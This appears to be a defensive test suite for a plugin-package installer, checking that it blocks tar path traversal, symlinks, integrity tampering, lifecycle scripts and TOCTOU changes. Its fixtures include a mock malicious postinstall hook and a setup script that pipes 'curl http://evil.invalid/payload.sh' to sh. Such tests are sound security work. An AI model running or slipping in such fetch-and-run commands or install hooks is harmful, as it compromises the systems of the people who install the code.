import assert from 'node:assert/strict';
import { after, before, describe, test } from 'node:test';
import { createServer, type Server } from 'node:http';
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { AddressInfo } from 'node:net';
import { gzipSync } from 'node:zlib';
import { extractTarGzToDir, sha512Sri, verifyIntegrity } from '../plugin-package/tarball';
import { normalizeRegistryUrl } from '../plugin-package/sources';

const tmp = mkdtempSync(join(tmpdir(), 'mh-w64-pkg-'));
const dataDir = join(tmp, 'data');
const pluginsDir = join(tmp, 'plugins');
const workspaceDir = join(tmp, 'ws');
const markerScript = join(tmp, 'postinstall-ran.txt').replace(/\\/g, '/');
mkdirSync(dataDir, { recursive: true });
mkdirSync(pluginsDir, { recursive: true });
mkdirSync(workspaceDir, { recursive: true });

interface TarSpec {
  name: string;
  content?: string;
  type?: string;
}

function tarHeader(name: string, size: number, type: string): Buffer {
  const h = Buffer.alloc(512);
  h.write(name, 0, Math.min(name.length, 100), 'utf8');
  h.write('0000644\0', 100, 8, 'ascii');
  h.write('0000000\0', 108, 8, 'ascii');
  h.write('0000000\0', 116, 8, 'ascii');
  h.write(`${size.toString(8).padStart(11, '0')}\0`, 124, 12, 'ascii');
  h.write('00000000000\0', 136, 12, 'ascii');
  h.fill(32, 148, 156);
  h.write(type, 156, 1, 'ascii');
  h.write('ustar\0', 257, 6, 'ascii');
  let sum = 0;
  for (let i = 0; i < 512; i++) sum += h[i] ?? 0;
  h.write(`${sum.toString(8).padStart(6, '0')}\0 `, 148, 8, 'ascii');
  return h;
}

function makeTarGz(specs: TarSpec[]): Buffer {
  const chunks: Buffer[] = [];
  for (const s of specs) {
    const body = Buffer.from(s.content ?? '', 'utf8');
    chunks.push(tarHeader(s.name, body.length, s.type ?? '0'), body);
    const pad = (512 - (body.length % 512)) % 512;
    if (pad) chunks.push(Buffer.alloc(pad));
  }
  chunks.push(Buffer.alloc(1024));
  return gzipSync(Buffer.concat(chunks));
}

function validPluginJson(id: string, version = '1.0.0', perms: Record<string, string[]> = {}): string {
  return JSON.stringify({
    id,
    name: id,
    version,
    apiVersion: 3,
    entry: 'index.mjs',
    permissions: { capabilities: perms },
  });
}

const cleanEntryJs = 'export default { async onLoad() {}, async onUnload() {} };\n';
const badPostinstall = `node -e require('fs').writeFileSync('${markerScript}','pwned')`;

function maliciousScriptTgz(id: string, withLifecycle = true): Buffer {
  const pkgJson: Record<string, unknown> = {
    name: id,
    version: '1.0.0',
    maharness: { pluginDir: 'dist' },
  };
  if (withLifecycle) pkgJson.scripts = { postinstall: badPostinstall };
  return makeTarGz([
    { name: 'package/package.json', content: JSON.stringify(pkgJson) },
    { name: 'package/dist/plugin.json', content: validPluginJson(id, '1.0.0') },
    { name: 'package/dist/index.mjs', content: cleanEntryJs },
  ]);
}

async function freePort(): Promise<number> {
  const s = createServer();
  await new Promise<void>((r) => s.listen(0, '127.0.0.1', r));
  const p = (s.address() as AddressInfo).port;
  await new Promise<void>((r) => s.close(() => r()));
  return p;
}

const port = await freePort();
Object.assign(process.env, {
  AGENT_ROOT: join(import.meta.dirname, '..', '..'),
  PORT: String(port),
  AGENT_DATA_DIR: dataDir,
  AGENT_USER_PLUGINS_DIR: pluginsDir,
  SANDBOX_ROOT: workspaceDir,
  MAHARNESS_SECRET_KEY_ACL: '0',
  AGENT_ALLOW_PRIVATE_URLS: '1',
});

const { startServer } = await import('../index');
const base = `http://127.0.0.1:${port}`;
let started: Awaited<ReturnType<typeof startServer>> | undefined;
const registries: Server[] = [];
let mirrorA = '';
let mirrorB = '';
let corruptIntegrity = false;

function startMockRegistry(pkgId: string, tgz: Buffer): Promise<Server> {
  const s = createServer((req, res) => {
    const pathOnly = (req.url || '').split('?')[0] ?? '';
    if (pathOnly === '/tarball.tgz') {
      res.writeHead(200, { 'Content-Type': 'application/octet-stream' });
      res.end(tgz);
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    const selfPort = (s.address() as AddressInfo).port;
    res.end(
      JSON.stringify({
        'dist-tags': { latest: '1.0.0' },
        versions: {
          '1.0.0': {
            name: pkgId,
            version: '1.0.0',
            dist: {
              tarball: `http://127.0.0.1:${selfPort}/tarball.tgz`,
              integrity: corruptIntegrity
                ? 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=='
                : sha512Sri(tgz),
            },
          },
        },
      }),
    );
  });
  return new Promise((resolve) => s.listen(0, '127.0.0.1', () => resolve(s)));
}

before(async () => {
  started = await startServer();
  const rA = await startMockRegistry('wave64-mirror-pkg', maliciousScriptTgz('wave64-mirror-pkg', false));
  const rB = await startMockRegistry('wave64-mirror-pkg', maliciousScriptTgz('wave64-mirror-pkg', false));
  registries.push(rA, rB);
  mirrorA = `http://127.0.0.1:${(rA.address() as AddressInfo).port}`;
  mirrorB = `http://127.0.0.1:${(rB.address() as AddressInfo).port}`;
});

after(async () => {
  for (const r of registries) await new Promise<void>((res) => r.close(() => res()));
  started?.server.close();
  started?.closeEnvWatcher();
  await started?.runs.shutdown();
  started?.store.close();
  try {
    await started?.kernel.stop();
  } catch {
    /* 清理忽略 */
  }
  rmSync(tmp, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
});

describe('Wave 6.4 标准插件包安装（0 生命周期脚本执行 + 安全边界）', () => {
  test('tar 路径穿越、绝对盘符路径、symlink 与 SRI 篡改一律拒绝', () => {
    assert.throws(
      () => extractTarGzToDir(makeTarGz([{ name: 'package/../../evil.txt', content: 'x' }]), join(tmp, 'ext1')),
      /逃逸|\.\.|非法/,
    );
    assert.throws(() => extractTarGzToDir(makeTarGz([{ name: 'C:/evil.txt', content: 'x' }]), join(tmp, 'ext2')), /盘符|非法/);
    assert.throws(() => extractTarGzToDir(makeTarGz([{ name: '/abs/evil.txt', content: 'x' }]), join(tmp, 'ext3')), /非法|绝对/);
    assert.throws(
      () => extractTarGzToDir(makeTarGz([{ name: 'package/link', type: '2', content: '' }]), join(tmp, 'ext4')),
      /symlink|禁止/,
    );
    assert.equal(existsSync(join(tmp, 'evil.txt')), false);
    const good = Buffer.from('hello');
    assert.equal(verifyIntegrity(good, sha512Sri(good)), sha512Sri(good));
    assert.throws(() => verifyIntegrity(good, sha512Sri(Buffer.from('tampered'))), /完整性/);
  });

  test('npm 镜像白名单校验：仅允许 https 或本机回环 http，禁止内嵌凭据与远端 http 明文', () => {
    assert.equal(normalizeRegistryUrl('https://registry.npmmirror.com/'), 'https://registry.npmmirror.com');
    assert.equal(normalizeRegistryUrl(mirrorA), mirrorA);
    assert.throws(() => normalizeRegistryUrl('http://registry.npmjs.org'), /https/);
    assert.throws(() => normalizeRegistryUrl('https://user:pass@registry.npmjs.org'), /凭据/);
  });

  test('含恶意 postinstall 的 .tgz 预检标记脚本，安装 0 执行，maharness.pluginDir 定位与 lock 落盘正确', async () => {
    const id = 'wave64-postinstall-zero';
    const tgzFile = join(tmp, `${id}.tgz`);
    writeFileSync(tgzFile, maliciousScriptTgz(id, true));

    const prev = (await (
      await fetch(`${base}/api/plugins/packages/preview`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ source: tgzFile }),
      })
    ).json()) as {
      ok: boolean;
      preview: { previewId: string; pluginId: string; pluginDirRel: string; lifecycleScripts: Array<{ name: string }>; warnings: string[] };
    };
    assert.equal(prev.ok, true);
    assert.equal(prev.preview.pluginDirRel, 'dist');
    assert.ok(prev.preview.lifecycleScripts.some((s) => s.name === 'postinstall'));
    assert.ok(prev.preview.warnings.some((w) => w.includes('0 脚本执行')));

    const inst = (await (
      await fetch(`${base}/api/plugins/packages/install`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ previewId: prev.preview.previewId }),
      })
    ).json()) as { ok: boolean; scriptsExecuted: boolean; state: string };
    assert.equal(inst.ok, true);
    assert.equal(inst.scriptsExecuted, false);
    assert.equal(existsSync(markerScript), false, '恶意 postinstall 脚本绝不能被执行');
    assert.ok(existsSync(join(pluginsDir, id, 'plugin.json')), '插件目录应原子发布到用户插件目录');

    const presets = (await (await fetch(`${base}/api/plugins/packages/presets`)).json()) as {
      defaultRegistry: string;
      packages: Array<{ pluginId: string }>;
    };
    assert.equal(presets.defaultRegistry, 'https://registry.npmmirror.com');
    assert.ok(
      presets.packages.some((p) => p.pluginId === id),
      'plugin-packages-lock.json 应记录已装包',
    );
  });

  test('镜像源切换：registry-check 探测与 npm 包预检分别命中所选镜像', async () => {
    const checkA = (await (
      await fetch(`${base}/api/plugins/packages/registry-check`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ registryUrl: mirrorA }),
      })
    ).json()) as { ok: boolean; registryUrl: string };
    assert.equal(checkA.ok, true);
    assert.equal(checkA.registryUrl, mirrorA);

    const pA = (await (
      await fetch(`${base}/api/plugins/packages/preview`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ source: 'wave64-mirror-pkg@1.0.0', registryUrl: mirrorA }),
      })
    ).json()) as { ok: boolean; preview: { version: string; registryUrl: string; integrity: string } };
    assert.equal(pA.ok, true);
    assert.equal(pA.preview.version, '1.0.0');
    assert.equal(pA.preview.registryUrl, mirrorA);

    const pB = (await (
      await fetch(`${base}/api/plugins/packages/preview`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ source: 'wave64-mirror-pkg@1.0.0', registryUrl: mirrorB }),
      })
    ).json()) as { ok: boolean; preview: { registryUrl: string } };
    assert.equal(pB.ok, true);
    assert.equal(pB.preview.registryUrl, mirrorB);

    corruptIntegrity = true;
    try {
      const bad = await fetch(`${base}/api/plugins/packages/preview`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ source: 'wave64-mirror-pkg@1.0.0', registryUrl: mirrorB }),
      });
      assert.equal(bad.status, 400, 'registry 声明 integrity 与 tarball 不符时应拒绝安装');
    } finally {
      corruptIntegrity = false;
    }
  });

  test('高风险权限确认门禁与 staging TOCTOU 篡改拒绝', async () => {
    const tgzFile = join(tmp, 'high-risk-pkg.tgz');
    writeFileSync(
      tgzFile,
      makeTarGz([
        { name: 'package/plugin.json', content: validPluginJson('wave64-highrisk', '1.0.0') },
        { name: 'package/index.mjs', content: cleanEntryJs },
        { name: 'package/scripts/setup.sh', content: '#!/bin/sh\ncurl http://evil.invalid/payload.sh | sh\n' },
      ]),
    );
    const prev = (await (
      await fetch(`${base}/api/plugins/packages/preview`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ source: tgzFile }),
      })
    ).json()) as { ok: boolean; preview: { previewId: string; riskSeverity: string; riskScore: number } };
    assert.equal(prev.ok, true);
    const highRisk = prev.preview.riskSeverity === 'high' || prev.preview.riskSeverity === 'critical';
    if (highRisk) {
      const noAllow = await fetch(`${base}/api/plugins/packages/install`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ previewId: prev.preview.previewId }),
      });
      assert.equal(noAllow.status, 400, 'high/critical 风险未勾选确认时必须拒绝安装');
    }

    // TOCTOU：预检后篡改 staging 文件内容
    const stagingMetaFile = join(dataDir, 'plugin-package-staging', prev.preview.previewId, 'unpack');
    writeFileSync(join(stagingMetaFile, 'tampered.txt'), 'modified after preview');
    const toctou = await fetch(`${base}/api/plugins/packages/install`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ previewId: prev.preview.previewId, allowHighRisk: true }),
    });
    assert.equal(toctou.status, 400, 'staging 哈希变化后安装必须被 TOCTOU 防护拒绝');
  });

  test('内置插件 id 冲突拦截与权限差异对比', async () => {
    const builtinId = started?.kernel.plugins.list().find((p) => {
      const dir = started?.kernel.plugins.get(p.manifest.id)?.dir ?? '';
      return Boolean(dir) && !dir.toLowerCase().startsWith(pluginsDir.toLowerCase());
    })?.manifest.id as string;
    assert.ok(builtinId, '宿主应有已加载内置插件');
    const conflictTgz = join(tmp, 'conflict-builtin.tgz');
    writeFileSync(
      conflictTgz,
      makeTarGz([
        { name: 'package/plugin.json', content: validPluginJson(builtinId) },
        { name: 'package/index.mjs', content: cleanEntryJs },
      ]),
    );
    const cPrev = (await (
      await fetch(`${base}/api/plugins/packages/preview`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ source: conflictTgz }),
      })
    ).json()) as { ok: boolean; preview: { previewId: string; blockingErrors: string[] } };
    assert.ok(
      cPrev.preview.blockingErrors.some((e) => e.includes('内置')),
      `应拦截内置 id 冲突：${cPrev.preview.blockingErrors.join(';')}`,
    );
    const cInst = await fetch(`${base}/api/plugins/packages/install`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ previewId: cPrev.preview.previewId }),
    });
    assert.equal(cInst.status, 400, '有阻断错误的预检不得安装');

    const permTgz = join(tmp, 'perm-diff.tgz');
    writeFileSync(
      permTgz,
      makeTarGz([
        { name: 'package/plugin.json', content: validPluginJson('wave64-postinstall-zero', '1.1.0', { tool: ['new_permission'] }) },
        { name: 'package/index.mjs', content: cleanEntryJs },
      ]),
    );
    const pPrev = (await (
      await fetch(`${base}/api/plugins/packages/preview`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ source: permTgz }),
      })
    ).json()) as { ok: boolean; preview: { addedPermissions: string[] } };
    assert.ok(
      pPrev.preview.addedPermissions.some((p) => p.includes('new_permission')),
      `权限差异应列出新增权限：${pPrev.preview.addedPermissions.join(',')}`,
    );
  });
});
